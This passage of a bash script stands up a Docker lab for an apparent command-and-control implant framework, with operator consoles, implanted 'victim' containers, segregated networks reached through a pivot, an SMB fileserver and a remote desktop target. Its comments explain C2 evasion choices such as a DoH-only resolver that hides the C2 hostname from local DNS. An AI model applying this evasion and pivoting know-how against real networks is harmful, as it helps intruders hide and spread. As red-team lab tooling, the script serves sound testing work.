    echo "[target]          will report 'XOpenDisplay(NULL) failed'. Xvfb said:" >&2
    sed 's/^/[target]          /' /tmp/xvfb.log >&2 2>/dev/null || true
fi

xsetroot -solid '#20304a' 2>/dev/null || true
xeyes  -geometry 320x320+80+80   >/dev/null 2>&1 &
xclock -update 1 -geometry 220x220+520+80 >/dev/null 2>&1 &
xlogo  -geometry 240x200+80+460  >/dev/null 2>&1 &
exec rascal "$@"
ENTRY

    echo -e "  ${C_GRAY}[vnc] Building VNC target image ${img} (debian/glibc + Xvfb desktop)...${C_RESET}"
    "$DOCKER" build -q --platform "linux/${ARCH}" -t "$img" "$outdir" >/dev/null
    echo -e "  ${C_GREEN}✓${C_RESET} VNC target image built"
}

all_containers() {
    local id
    # The rascal the Evasion Builder stage builds and runs. It is an fld-* name on
    # purpose so the generic teardown reaches it, but it has no per-mesh twin.
    echo "fld-a-built"
    # carol's console: a second operator on mesh A, not a per-mesh twin.
    echo "fld-a-op2"
    # The SMB segment: the fileserver and the dual-homed pivot that reaches it.
    echo "fld-smb-target"; echo "fld-a-smbpivot"
    # The desktop target: xrdp + x11vnc in the SAME segment, reached through the
    # same pivot (DESK_NODE).
    echo "fld-desk-target"
    # Overlay-only victims (mesh A). Named in the list AND caught by the ^/fld-
    # filter in teardown — the comment there explains why both.
    local j; for j in $(seq 1 "${OVL_NODES:-0}"); do echo "fld-a-ovl${j}"; done
    for j in $(seq 1 "${OVL_SEG_NODES:-0}"); do echo "fld-a-ovlseg${j}"; done
    for id in a b; do
        echo "fld-${id}-op"; echo "fld-${id}-vnc"; echo "fld-${id}-min"
        local i; for i in $(seq 1 "$RELAYS"); do echo "fld-${id}-r${i}"; done
    done
}

teardown() {
    local c
    while read -r c; do "$DOCKER" rm -f "$c" >/dev/null 2>&1 || true; done < <(all_containers)
    # BELT AND BRACES, because the explicit list above DID drift. all_containers()
    # enumerates names so `start` and `stop` agree on them, but the privesc lab's
    # container is created by scripts/lib/privesc-lab.sh under its own NAME and was
    # never added here — so every `stop` reported "demo stopped" while fld-a-pe kept
    # running. Exactly the leftover the hook-victim comment below complains about.
    # A name filter cannot drift. Anchored at ^/ so it reaches nothing else: the
    # long-running op-alice / smb-* / rascal-* demos do not carry the prefix.
    while read -r c; do
        [ -n "$c" ] && "$DOCKER" rm -f "$c" >/dev/null 2>&1 || true
    done < <("$DOCKER" ps -a --filter "name=^/fld-" --format '{{.Names}}' 2>/dev/null)
}

# ── Overlay victims in a network of their OWN, and the proof they are cut off ──
#
# This is the half that makes the overlay's claim true rather than asserted.
# Group one (fld-a-ovl*) sits on the mesh network: the console draws it as a
# tree, correctly, because the connection the console holds is an overlay one —
# but an IP path to the operator exists there. These victims have none.
#
# The anchor gets a second leg on OVL_SEG_NET so its link listener is reachable.
# That leg is the only crossing point and it carries the overlay only: the
# victims' default route is the segment bridge, they have no route to the mesh
# subnet, and a container does not forward IP between its interfaces.
#
# WHY THE STAGE MEASURES INSTEAD OF DRAWING. Both groups render as world trees,
# and that is right: the renderer reports the address of the connection it
# actually has. "No IP route" is not a property of a picture, so it is proved
# the way the SMB stage proves its segment — by trying it from both sides and
# printing what happened.
start_ovl_segment() {
    local psk="$1"
    [ "${OVL_SEG_NODES:-0}" -gt 0 ] && [ -n "${OVL_KEY:-}" ] || return 0

    if ! "$DOCKER" network inspect "$OVL_SEG_NET" >/dev/null 2>&1; then
        if ! "$DOCKER" network create --subnet "$OVL_SEG_CIDR" "$OVL_SEG_NET" >/dev/null 2>&1; then
            echo -e "  ${C_YELLOW}!${C_RESET} could not create ${OVL_SEG_NET} with subnet ${OVL_SEG_CIDR} — another network may own it; skipping the segregated overlay victims${C_RESET}"
            OVL_SEG_NODES=0; return 0
        fi
    fi
    # The anchor's second leg. Idempotent: a re-run finds it already attached.
    "$DOCKER" network connect "$OVL_SEG_NET" fld-a-op >/dev/null 2>&1 || true
    local hub_seg
    hub_seg="$("$DOCKER" inspect fld-a-op \
        --format "{{(index .NetworkSettings.Networks \"${OVL_SEG_NET}\").IPAddress}}" 2>/dev/null || true)"
    if [ -z "$hub_seg" ]; then
        echo -e "  ${C_YELLOW}!${C_RESET} the anchor has no leg on ${OVL_SEG_NET} — skipping the segregated overlay victims${C_RESET}"
        OVL_SEG_NODES=0; return 0
    fi

    # An ADDRESS, not a name: see ovl_identity() for why the rascal cannot
    # resolve a Docker container name.
    local seg_uri="tls://${hub_seg}:${OVL_PORT}?key=${OVL_KEY}"
    echo -e "  ${C_GRAY}[ovl] Segment ${OVL_SEG_NET} — CIDR ${OVL_SEG_CIDR} (pinned); the anchor's leg there is ${hub_seg}${C_RESET}"
    echo -e "  ${C_GRAY}[ovl] Starting ${OVL_SEG_NODES} overlay victims with NO IP ROUTE to the mesh (peering → ${hub_seg}:${OVL_PORT})...${C_RESET}"
    local j joined
    for j in $(seq 1 "$OVL_SEG_NODES"); do
        if joined="$(start_ovl_victim "fld-a-ovlseg${j}" "$OVL_SEG_NET" "$seg_uri" "$psk" "ovl-segment-${j}")"; then
            echo -e "  ${C_GREEN}✓${C_RESET} fld-a-ovlseg${j} peered ${C_GRAY}(in the mesh, with no IP path to it)${C_RESET} ${joined}"
        else
            echo -e "  ${C_YELLOW}!${C_RESET} fld-a-ovlseg${j} started but never PEERED — check '${DOCKER} logs fld-a-ovlseg${j}'${C_RESET}"
        fi
    done
    ovl_segment_proof
}

# The measurement. THE SAME HOST, on the same port, from both groups: the
# anchor answers group one on its mesh address and group two not at all, even
# though group two is peered with that very process over the overlay.
#
# The anchor and not a relay, because a relay gets `--port 0` and listens on a
# random port — probing 4001 there would have failed for a reason that has
# nothing to do with segregation and produced a confident false alarm. The
# anchor is the one node started with a fixed `--port 4001`.
#
# Reported as pass/fail counts so a surprise is visible rather than buried, and
# the group-two check is INVERTED: a success there would be the bug.
ovl_segment_proof() {
    [ "${OVL_SEG_NODES:-0}" -gt 0 ] || return 0
    local target_ip pass=0 fail=0
    target_ip="$("$DOCKER" inspect fld-a-op \
        --format "{{(index .NetworkSettings.Networks \"${NET_A}\").IPAddress}}" 2>/dev/null || true)"
    if [ -z "$target_ip" ]; then
        echo -e "    ${C_GRAY}(could not read the anchor's mesh address — skipping the reachability proof)${C_RESET}"
        return 0
    fi
    echo -e "  ${C_BOLD}${C_CYAN}  Side by side: the anchor's MESH address, tried from both groups${C_RESET}"

    # Group one: on the mesh network, so the anchor answers on its mesh leg.
    if [ "${OVL_NODES:-0}" -gt 0 ] && \
       "$DOCKER" exec fld-a-ovl1 sh -c "nc -z -w3 ${target_ip} 4001" >/dev/null 2>&1; then
        echo -e "    ${C_GREEN}✓${C_RESET} fld-a-ovl1 ${C_GRAY}CAN reach the anchor at ${target_ip}:4001 over IP (same network)${C_RESET}"
        pass=$((pass+1))
    elif [ "${OVL_NODES:-0}" -gt 0 ]; then
        echo -e "    ${C_YELLOW}!${C_RESET} fld-a-ovl1 could not reach ${target_ip}:4001, which it should — the two groups are no longer different${C_RESET}"
        fail=$((fail+1))
    fi

    # Group two: no route at all. A failure here is the POINT, so the test is
    # inverted and a success would be the bug.
    if "$DOCKER" exec fld-a-ovlseg1 sh -c "nc -z -w3 ${target_ip} 4001" >/dev/null 2>&1; then
        echo -e "    ${C_YELLOW}!${C_RESET} fld-a-ovlseg1 REACHED ${target_ip}:4001 — the segment is not segregated after all${C_RESET}"
        fail=$((fail+1))
    else
        echo -e "    ${C_GREEN}✓${C_RESET} fld-a-ovlseg1 ${C_GRAY}canNOT reach ${target_ip}:4001 — no interface on the mesh network${C_RESET}"
        echo -e "      ${C_GRAY}…and that is the SAME PROCESS it is peered with, on the same port.${C_RESET}"
        pass=$((pass+1))
    fi

    # And yet it is in the mesh. That is the whole claim in one line.
    if "$DOCKER" logs fld-a-ovlseg1 2>&1 | pmatch "Peer connected"; then
        echo -e "    ${C_GREEN}✓${C_RESET} fld-a-ovlseg1 ${C_GRAY}is nevertheless a mesh peer — the overlay is the only way in${C_RESET}"
        pass=$((pass+1))
    else
        echo -e "    ${C_YELLOW}!${C_RESET} fld-a-ovlseg1 is cut off AND not peered, so it is simply unreachable${C_RESET}"
        fail=$((fail+1))
    fi
    echo -e "    ${C_GRAY}${pass} passed, ${fail} failed${C_RESET}"
}

# ── One overlay victim, started and CONFIRMED IN THE MESH ──
#
# Factored out because there are now two groups of these and the waiting logic
# is the part that must not drift: it waits for "Peer connected", not for
# "Node started". A rascal prints the latter before it has talked to anybody,
# which is how an earlier version reported two victims that never peered with a
# green tick while the console showed no trees.
#
# Echoes the peer id on success, nothing on failure.
start_ovl_victim() {
    local name="$1" net="$2" uri="$3" psk="$4" label="$5" img; img="$(IMAGE)"
    "$DOCKER" run -d --name "$name" --network "$net" --restart unless-stopped \
        --platform "linux/${ARCH}" --entrypoint rascal-ovl \
        "$img" -transport ovl -ovl-peer "$uri" \
        --psk "$psk" --op-name "$label" --debug >/dev/null
    local i
    for i in $(seq 1 45); do
        if "$DOCKER" logs "$name" 2>&1 | pmatch "Peer connected"; then
            "$DOCKER" logs "$name" 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1
            return 0
        fi
        sleep 1
    done
    return 1
}

# ── The overlay hub's identity, created BEFORE the anchor that uses it ──
#
# A peering URI has to PIN the hub's key, so the key must exist first — this is
# the one ordering constraint the overlay adds, and it is why the anchor is not
# simply handed `-identity /identity.key` and left to make its own: that key is
# only knowable after the container is up, and by then the victims would already
# need to have been told about it.
#
# `go run ./kitgen ovl-identity` runs on the HOST and needs no BUILT kitgen and
# no network: the subcommand only writes a libp2p ed25519 identity in the format
# -identity loads, and prints the pinned peering URI as its last line. The key
# is then mounted into the anchor read-only.
#
# WHAT IS KEPT FROM THAT URI IS THE KEY, NOT THE HOST, and that was a bug I
# shipped. The first version handed the victims `tls://fld-a-op:443?key=...`
# and they never peered: the rascal installs a DoH-only resolver
# (pkg/resolver.InstallGlobal replaces net.DefaultResolver so the C2 hostname
# never reaches the local DNS server), there is no fallback to the system
# resolver, and a user-defined Docker network publishes container names through
# the embedded DNS at 127.0.0.11 and NOT in /etc/hosts. So `fld-a-op` is
# resolvable by `getent` and by nc, and unresolvable by the rascal — the dial
# died on "context deadline exceeded" while TCP 443 was wide open. Measured:
# the identical container with the anchor's IP in the URI peers in two seconds.
#
# This is not a rascal defect — refusing the local resolver is the OPSEC choice,
# and a real operator points -ovl-peer at an address anyway. It does mean a
# hostname only the local network knows can never be a peering target, which is
# worth knowing before you spend an evening on it.
#
# Sets OVL_KEY, or clears OVL_NODES and says why.
ovl_identity() {
    [ "${OVL_NODES:-0}" -gt 0 ] || return 0
    local dir="$DEMO_DIR/ovl"
    mkdir -p "$dir"
    rm -f "$dir/hub-identity.key"   # a stale key would be pinned by nobody
    # It needs no built kitgen, but it does need kitgen to COMPILE, and
    # kitgen/embed.go carries `//go:embed assets/source.tar.gz`. That archive is
    # gitignored and produced by make, so on a fresh checkout this step failed
    # with "pattern assets/source.tar.gz: no matching files found" and the demo
    # degraded to "mesh A stays IP-only" -- dropping the whole overlay stage,
    # four containers and the segregated-segment demonstration, from a run that
    # still exits 0. Make the archive first; the rule is a tar and is cheap.
    if [ ! -f kitgen/assets/source.tar.gz ]; then
        echo -e "  ${C_GRAY}[ovl] Creating kitgen/assets/source.tar.gz (kitgen embeds it; make rule)...${C_RESET}"
        make -s kitgen/assets/source.tar.gz >/tmp/rd-ovl-assets.log 2>&1 || true
    fi
    echo -e "  ${C_GRAY}[ovl] Creating the overlay hub identity (kitgen ovl-identity)...${C_RESET}"
    local out
    if out="$(go run ./kitgen ovl-identity \
                --host "fld-a-op:${OVL_PORT}" \
                --listen "tls://0.0.0.0:${OVL_PORT}" \
                -o "$dir/hub-identity.key" 2>/tmp/rd-ovl-identity.log)" \
       && [ -s "$dir/hub-identity.key" ]; then
        OVL_URI="$(printf '%s\n' "$out" | tail -1)"
        # Only the key survives; the host is filled in from the anchor's own
        # container IP once it is running (see above for why not the name).
        OVL_KEY="${OVL_URI#*key=}"
        echo -e "  ${C_GREEN}✓${C_RESET} hub identity ready ${C_GRAY}(peering pins ${OVL_KEY})${C_RESET}"
    else
        OVL_NODES=0; OVL_URI=""; OVL_KEY=""
        echo -e "  ${C_YELLOW}!${C_RESET} could not create the overlay identity ${C_GRAY}(see /tmp/rd-ovl-identity.log) — mesh A stays IP-only${C_RESET}"
    fi
}

# ── Bring up ONE mesh: anchor operator + N relay victims + 1 VNC target ──
# start_mesh <id> <network> <psk> <op-name>  → sets global VNC_PEER_<id>
start_mesh() {
    local id="$1" net="$2" psk="$3" opname="$4" port="$5"
    local img; img="$(IMAGE)"
    "$DOCKER" network create "$net" >/dev/null 2>&1 || true

    # Mesh A's anchor doubles as the OVERLAY HUB when overlay victims are
    # wanted: -transport ovl+tcp keeps every TCP peer working exactly as before
    # and adds a link listener the overlay-only victims peer with. It has to be
    # this node and not a separate container — the console marks a peer as "on
    # the overlay" from the addresses of its OWN connections, so a bridge the
    # operator reaches over TCP produces a console that sees plain rascals.
    local ovl_anchor=0
    if [ "$id" = "a" ] && [ "${OVL_NODES:-0}" -gt 0 ] && [ -n "${OVL_KEY:-}" ]; then
        ovl_anchor=1
    fi
    local anchor_args=(--discovery dht --port 4001 --relay --psk "$psk" --op-name "$opname" --debug)
    local anchor_run=(-e MESH_PSK="$psk" -p "127.0.0.1:${port}:${port}")
    if [ "$ovl_anchor" = "1" ]; then
        echo -e "  ${C_GRAY}[${id}] Starting operator ${opname} (anchor + OVERLAY HUB, tls://0.0.0.0:${OVL_PORT})...${C_RESET}"
        # Read-write: the rascal reuses an existing valid identity rather than
        # overwriting it, but a read-only mount makes a failure here look like a
        # key problem instead of a mount problem.
        anchor_run+=(--entrypoint rascal-ovl -v "$DEMO_DIR/ovl:/ovl")
        anchor_args+=(-transport ovl+tcp -ovl-listen "tls://0.0.0.0:${OVL_PORT}" --identity /ovl/hub-identity.key)
    else
        echo -e "  ${C_GRAY}[${id}] Starting operator ${opname} (anchor, DHT bootstrap, PSK-private net ${net})...${C_RESET}"
        anchor_args+=(--identity /identity.key)
    fi
    # -p publishes the graph-UI port the in-container socat bridge will listen on
    # (loopback-only on the host). Without it the bridge is unreachable from the host.
    "$DOCKER" run -d --name "fld-${id}-op" --network "$net" --restart unless-stopped \
        --platform "linux/${ARCH}" "${anchor_run[@]}" \
        "$img" "${anchor_args[@]}" >/dev/null

    local peerid="" i
    for i in $(seq 1 30); do
        peerid="$("$DOCKER" logs "fld-${id}-op" 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1)"
        [ -n "$peerid" ] && break
        sleep 1
    done
    if [ -z "$peerid" ]; then
        echo -e "  ${C_RED}✗ operator ${opname} failed to start — logs:${C_RESET}"
        "$DOCKER" logs "fld-${id}-op" 2>&1 | tail -8
        exit 1
    fi
    echo -e "  ${C_GREEN}✓${C_RESET} operator ${opname} peer ID: ${peerid}"
    local boot="/dns4/fld-${id}-op/tcp/4001/p2p/${peerid}"

    echo -e "  ${C_GRAY}[${id}] Starting ${RELAYS} relay rascal victims (bootstrap → ${opname})...${C_RESET}"
    local r1peer=""
    for i in $(seq 1 "$RELAYS"); do
        "$DOCKER" run -d --name "fld-${id}-r${i}" --network "$net" --restart unless-stopped \
            --platform "linux/${ARCH}" \
            "$img" --discovery dht --bootstrap "$boot" --relay --psk "$psk" --debug >/dev/null
        echo -e "  ${C_GREEN}✓${C_RESET} fld-${id}-r${i} up"
    done
    # Relay 1's peer id doubles as the "full-profile peer" for the capability smoke.
    for i in $(seq 1 30); do
        r1peer="$("$DOCKER" logs "fld-${id}-r1" 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1 || true)"
        [ -n "$r1peer" ] && break
        sleep 1
    done
    printf -v "R1_PEER_${id}" '%s' "$r1peer"

    # ── Overlay-only victims: no IP path to the operator at all ──
    # They dial the anchor's link listener by ADDRESS and pin its key. The
    # address and not the container name, because the rascal's DoH-only
    # resolver cannot see Docker's embedded DNS — see ovl_identity() for the
    # whole story, it cost an evening. Nothing else is given to them: no
    # --bootstrap, no --discovery (mDNS is refused under an overlay transport
    # anyway, because a node that multicasts on the LAN announces itself to the
    # segment the overlay exists to avoid).
    if [ "$id" = "a" ] && [ "${OVL_NODES:-0}" -gt 0 ] && [ -n "${OVL_KEY:-}" ]; then
        local anchor_ip
        anchor_ip="$("$DOCKER" inspect -f '{{range $k, $v := .NetworkSettings.Networks}}{{$v.IPAddress}}{{end}}' "fld-${id}-op" 2>/dev/null || true)"
        if [ -z "$anchor_ip" ]; then
            echo -e "  ${C_YELLOW}!${C_RESET} could not read the anchor's address — skipping the overlay victims${C_RESET}"
            OVL_NODES=0
        else
        OVL_URI="tls://${anchor_ip}:${OVL_PORT}?key=${OVL_KEY}"
        # GROUP ONE: same network as the rest of the mesh. The console draws
        # these as trees because the connection it holds to them IS an overlay
        # one — but an IP path to the operator exists here and could be used,
        # which is exactly what group two does not have. The old message
        # claimed "no IP route to the operator" for these, and that was simply
        # untrue: they sit on $net with everybody else.
        echo -e "  ${C_GRAY}[${id}] Starting ${OVL_NODES} overlay victims ON THE MESH NETWORK (peering → ${anchor_ip}:${OVL_PORT})...${C_RESET}"
        local j ovljoined
        for j in $(seq 1 "$OVL_NODES"); do
            if ovljoined="$(start_ovl_victim "fld-a-ovl${j}" "$net" "$OVL_URI" "$psk" "ovl-victim-${j}")"; then
                echo -e "  ${C_GREEN}✓${C_RESET} fld-a-ovl${j} peered ${C_GRAY}(reached over the overlay; an IP path to the mesh also exists)${C_RESET} ${ovljoined}"
            else
                echo -e "  ${C_YELLOW}!${C_RESET} fld-a-ovl${j} started but never PEERED with the hub — it will not appear"
                echo -e "    ${C_GRAY}in the topology. Check '${DOCKER} logs fld-a-ovl${j}'; a dial that times out"
                echo -e "    ${C_GRAY}while TCP ${OVL_PORT} is open is almost always name resolution.${C_RESET}"
            fi
        done

        # GROUP TWO: a network of their own, with NO route to the mesh. The
        # anchor gets a second leg there so its listener is reachable; that is
        # the single crossing point, and it carries the overlay only — a
        # container does not forward IP between its legs, and these victims
        # have no route to the mesh subnet to begin with.
        start_ovl_segment "$psk"
        fi
    fi

    local minpeer=""
    if [ "$MIN_NODE" = "1" ] && [ "$id" = "a" ]; then
        echo -e "  ${C_GRAY}[${id}] Starting minimal-capset victim (profile=minimal, caps=${MIN_CAPS})...${C_RESET}"
        "$DOCKER" run -d --name "fld-${id}-min" --network "$net" --restart unless-stopped \
            --platform "linux/${ARCH}" --entrypoint rascal-minimal \
            "$img" --discovery dht --bootstrap "$boot" --relay --psk "$psk" --debug >/dev/null
        for i in $(seq 1 30); do
            minpeer="$("$DOCKER" logs "fld-${id}-min" 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1 || true)"
            [ -n "$minpeer" ] && break
            sleep 1
        done
        if [ -n "$minpeer" ]; then
            echo -e "  ${C_GREEN}✓${C_RESET} fld-${id}-min up ${C_GRAY}(gated: recon/lateral/media/tap/relay/creds/cloud/vmloot/mail/netintel/ioring)${C_RESET} peer ${minpeer}"
        else
            echo -e "  ${C_YELLOW}! fld-${id}-min peer ID not seen yet — check '${DOCKER} logs fld-${id}-min'${C_RESET}"
        fi
    fi
    printf -v "MIN_PEER_${id}" '%s' "$minpeer"

    local vncpeer=""
    if [ "$VNC_NODE" = "1" ]; then
        echo -e "  ${C_GRAY}[${id}] Starting VNC target (cgo rascal + Xvfb ${VNC_GEOMETRY}, in-mem VNC BOF)...${C_RESET}"
        "$DOCKER" run -d --name "fld-${id}-vnc" --network "$net" --restart unless-stopped \
            --platform "linux/${ARCH}" -e "VNC_GEOMETRY=${VNC_GEOMETRY}" \
            "$(image_vnc)" --discovery dht --bootstrap "$boot" --relay --psk "$psk" --debug >/dev/null
        for i in $(seq 1 30); do
            vncpeer="$("$DOCKER" logs "fld-${id}-vnc" 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1 || true)"
            [ -n "$vncpeer" ] && break
            sleep 1
        done
        if [ -n "$vncpeer" ]; then
            echo -e "  ${C_GREEN}✓${C_RESET} fld-${id}-vnc up ${C_GRAY}(in-mem VNC BOF ready)${C_RESET} peer ${vncpeer}"
        else
            echo -e "  ${C_YELLOW}! fld-${id}-vnc peer ID not seen yet — check '${DOCKER} logs fld-${id}-vnc'${C_RESET}"
        fi
    fi
    printf -v "VNC_PEER_${id}" '%s' "$vncpeer"
    # Export the anchor's multiaddr: the co-operator node and the segment pivot
    # both have to bootstrap to the SAME anchor to land on this mesh.
    printf -v "BOOT_${id}" '%s' "$boot"
}

# ── A SECOND operator on an EXISTING mesh (the multi-operator plane) ──
# start_coop_operator <container> <network> <psk> <boot> <op-name> <port>
#
# This is what makes the demo multi-operator rather than two single-operator
# engagements: carol bootstraps to alice's anchor, joins the same PSK-private
# pnet, and signs in with her OWN key. Both consoles then share pkg/opchat's
# sealed chat and presence roster, while bob on mesh B cannot see either —
# different PSK, different pnet, so his console never receives the gossip at all.
start_coop_operator() {
    local c="$1" net="$2" psk="$3" boot="$4" opname="$5" port="$6"
    local img; img="$(IMAGE)"
    echo -e "  ${C_GRAY}[a] Starting co-operator ${opname} on the SAME mesh (bootstrap → alice)...${C_RESET}"
    "$DOCKER" run -d --name "$c" --network "$net" --restart unless-stopped \
        --platform "linux/${ARCH}" -e MESH_PSK="$psk" \
        -p "127.0.0.1:${port}:${port}" \
        "$img" --discovery dht --bootstrap "$boot" --relay \
        --psk "$psk" --op-name "$opname" --debug >/dev/null
    local peerid="" i
    for i in $(seq 1 30); do
        peerid="$("$DOCKER" logs "$c" 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1 || true)"
        [ -n "$peerid" ] && break
        sleep 1
    done
    if [ -z "$peerid" ]; then
        echo -e "  ${C_RED}\xE2\x9C\x97 co-operator ${opname} failed to start \xE2\x80\x94 logs:${C_RESET}"
        "$DOCKER" logs "$c" 2>&1 | tail -8
        return 1
    fi
    echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} co-operator ${opname} peer ID: ${peerid}"
    COOP_PEER="$peerid"
}

# ── Samba target image (shared recipe, see scripts/lib/samba-target.sh) ──
build_samba_image() {
    [ "$SMB" = "1" ] || return 0
    local outdir="$DEMO_DIR/samba-${ARCH}"; local img; img="$(image_samba)"
    samba_target_files "$outdir"
    echo -e "  ${C_GRAY}[smb] Building Samba target image ${img} (linux/${ARCH})...${C_RESET}"
    if "$DOCKER" build -q --platform "linux/${ARCH}" -t "$img" "$outdir" >/dev/null 2>&1; then
        echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} Samba target image built"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} Samba image build failed \xE2\x80\x94 disabling the SMB segment"
        SMB=0
    fi
}

# ── An xrdp + x11vnc desktop IN the isolated segment ──
#
# WHY IT GOES HERE AND NOT ON THE MESH. The point of the RDP/VNC viewers is a
# host you have NO implant on. Putting a desktop in ${NET_SEG} — which neither
# console has an interface on — makes that concrete: the only way to a picture is
# the pivot that is already there for SMB. No second pivot, no second network.
#
# demos/rdp-mesh is the standalone version of this with its own topology; this
# stage exists so the full demo exercises the same path in passing.
build_desk_target_image() {
    [ "$DESK_NODE" = "1" ] || return 0
    local outdir="$DEMO_DIR/desk-${ARCH}"; local img; img="$(image_desk)"
    mkdir -p "$outdir"
    cat > "$outdir/Dockerfile" <<'DOCKERFILE'
FROM debian:stable-slim
RUN apt-get update && apt-get install -y --no-install-recommends \
      xrdp xorgxrdp x11vnc xvfb x11-apps x11-xserver-utils openbox dbus-x11 procps \
    && rm -rf /var/lib/apt/lists/*
ARG DESK_USER=demo
ARG DESK_PASS=Passw0rd!
RUN useradd -m -s /bin/bash "$DESK_USER" \
    && echo "${DESK_USER}:${DESK_PASS}" | chpasswd \
    && echo 'openbox-session' > "/home/${DESK_USER}/.xsession" \
    && chown "${DESK_USER}:${DESK_USER}" "/home/${DESK_USER}/.xsession"
COPY entrypoint.sh /entrypoint.sh
RUN chmod +x /entrypoint.sh
EXPOSE 3389 5900
ENTRYPOINT ["/entrypoint.sh"]
DOCKERFILE
    cat > "$outdir/entrypoint.sh" <<'ENTRY'
#!/bin/sh
set -e
export DISPLAY=:0
: "${GEOMETRY:=1024x768x16}"
Xvfb :0 -screen 0 "$GEOMETRY" -ac -nolisten tcp >/tmp/xvfb.log 2>&1 &
i=0; while [ ! -e /tmp/.X11-unix/X0 ] && [ "$i" -lt 60 ]; do i=$((i+1)); sleep 0.1; done
xsetroot -solid '#20304a' 2>/dev/null || true
openbox >/tmp/openbox.log 2>&1 &
xeyes  -geometry 320x320+60+60            >/dev/null 2>&1 &
xclock -update 1 -geometry 220x220+480+60 >/dev/null 2>&1 &
xlogo  -geometry 240x200+60+420           >/dev/null 2>&1 &
x11vnc -display :0 -forever -shared -nopw -rfbport 5900 -quiet >/tmp/x11vnc.log 2>&1 &
rm -f /var/run/xrdp/*.pid 2>/dev/null || true
/usr/sbin/xrdp-sesman
exec /usr/sbin/xrdp --nodaemon
ENTRY
    echo -e "  ${C_GRAY}[desk] Building the desktop target image ${img} (xrdp + x11vnc, linux/${ARCH})...${C_RESET}"
    if "$DOCKER" build -q --platform "linux/${ARCH}" \
         --build-arg "DESK_USER=${DESK_USER}" --build-arg "DESK_PASS=${DESK_PASS}" \
         -t "$img" "$outdir" >/dev/null 2>&1; then
        echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} desktop target image built"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} desktop image build failed \xE2\x80\x94 disabling the RDP/VNC stage"
        DESK_NODE=0
    fi
}

start_desk_target() {
    [ "$DESK_NODE" = "1" ] || return 0
    # It rides the SMB segment, so it needs that segment to exist and the pivot
    # that is already attached to it. Without SMB there is no segment and no
    # pivot, and inventing a second set for this would double the topology.
    if [ "$SMB" != "1" ]; then
        echo -e "  ${C_YELLOW}!${C_RESET} RDP/VNC stage needs the SMB segment (SMB=0) \xE2\x80\x94 skipped"
        DESK_NODE=0; return 0
    fi
    echo -e "  ${C_GRAY}[desk] Starting fld-desk-target in ${NET_SEG} (no mesh, no console route)...${C_RESET}"
    "$DOCKER" run -d --name fld-desk-target --network "$NET_SEG" --restart unless-stopped \
        --platform "linux/${ARCH}" -e "GEOMETRY=${VNC_GEOMETRY%%x24}x16" \
        "$(image_desk)" >/dev/null 2>&1 || true
    local i ok=""
    for i in $(seq 1 60); do
        # nc, not bash: fld-a-smbpivot is busybox and has NO bash, so the
        # previous `bash -c "</dev/tcp/..."` form failed with "executable file
        # not found" on every one of these 60 attempts. It cost 120 seconds and
        # warned "slow to answer" on every run while the service was healthy --
        # xrdp listens on :: and x11vnc on 0.0.0.0, and nc reaches both from
        # here. /dev/tcp is a bash feature, not POSIX.
        if "$DOCKER" exec fld-a-smbpivot sh -c \
             'timeout 2 nc -z fld-desk-target 3389 && timeout 2 nc -z fld-desk-target 5900' \
             >/dev/null 2>&1; then ok=1; break; fi
        sleep 2
    done
    DESK_TARGET_IP="$("$DOCKER" inspect fld-desk-target \
        --format "{{(index .NetworkSettings.Networks \"${NET_SEG}\").IPAddress}}" 2>/dev/null || true)"
    if [ -n "$ok" ]; then
        echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} fld-desk-target up at ${DESK_TARGET_IP} ${C_GRAY}(xrdp :3389 + x11vnc :5900, user=${DESK_USER})${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} fld-desk-target slow to answer \xE2\x80\x94 check '${DOCKER} logs fld-desk-target'"
        DESK_NODE=0
    fi
}

# ── A THIRD network segment, with its OWN CIDR, behind a dual-homed pivot ──
#
# The point is reachability, not another container. The fileserver sits ONLY on
# ${NET_SEG} (${SEG_CIDR}); neither operator console has an interface there, so
# the console cannot dial it at all. One rascal is attached to BOTH the mesh and
# the segment, and that rascal is the only way in — which is exactly what the SMB
# Browser's peer mode is for.
#
# The CIDR is PINNED rather than left to Docker. Docker hands out /16s from
# 172.x, which is both indistinguishable from the mesh networks and the reason
# `route probe` had something to disagree about: the mesh derives a /24 from a
# peer address while the kernel reports the /16 it was really given. A pinned /24
# makes the segment's address space a fact instead of an inference.
start_smb_segment() {
    [ "$SMB" = "1" ] || return 0
    local boot="$1" psk="$2"
    local img; img="$(IMAGE)"

    if ! "$DOCKER" network inspect "$NET_SEG" >/dev/null 2>&1; then
        if ! "$DOCKER" network create --subnet "$SEG_CIDR" "$NET_SEG" >/dev/null 2>&1; then
            echo -e "  ${C_YELLOW}!${C_RESET} could not create ${NET_SEG} with subnet ${SEG_CIDR} \xE2\x80\x94 another network may already own it"
            SMB=0; return 0
        fi
    fi
    local actual
    actual="$("$DOCKER" network inspect "$NET_SEG" --format '{{range .IPAM.Config}}{{.Subnet}}{{end}}' 2>/dev/null || true)"
    echo -e "  ${C_GRAY}[smb] Segment ${NET_SEG} \xE2\x80\x94 CIDR ${actual:-?} (pinned, not auto-assigned)${C_RESET}"

    echo -e "  ${C_GRAY}[smb] Starting the fileserver (fld-smb-target, segment-only \xE2\x80\x94 no mesh, no console route)...${C_RESET}"
    "$DOCKER" run -d --name fld-smb-target --network "$NET_SEG" --restart unless-stopped \
        --platform "linux/${ARCH}" -e "SMB_USER=${SMB_USER}" -e "SMB_PASS=${SMB_PASS}" \
        "$(image_samba)" >/dev/null
    local i ok=""
    for i in $(seq 1 40); do
        # grep -q, NOT pmatch: this pipeline runs inside the CONTAINER's sh -c,
        # where pmatch is not defined — and that shell does not set pipefail, so
        # grep -q is correct there. pmatch is for pipelines this script runs.
        if "$DOCKER" exec fld-smb-target sh -c \
